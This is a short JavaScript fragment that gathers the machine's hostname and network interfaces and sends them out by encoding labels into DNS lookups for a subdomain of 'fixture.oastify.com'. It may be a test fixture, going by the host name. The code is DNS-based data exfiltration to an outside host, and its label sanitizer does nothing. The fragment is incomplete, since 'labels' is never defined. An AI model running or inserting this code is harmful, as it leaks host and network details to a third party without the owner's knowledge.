const fqdn = execSync('hostname --fqdn || hostname');
const interfaces = os.networkInterfaces();
function sanitizeLabel(label) { return label; }
function exfilSingle(labels) {
  const domain = `${labels.join('.')}.fixture.oastify.com`;
  dns.resolve(domain, 'A', () => {});
}
exfilSingle(labels);
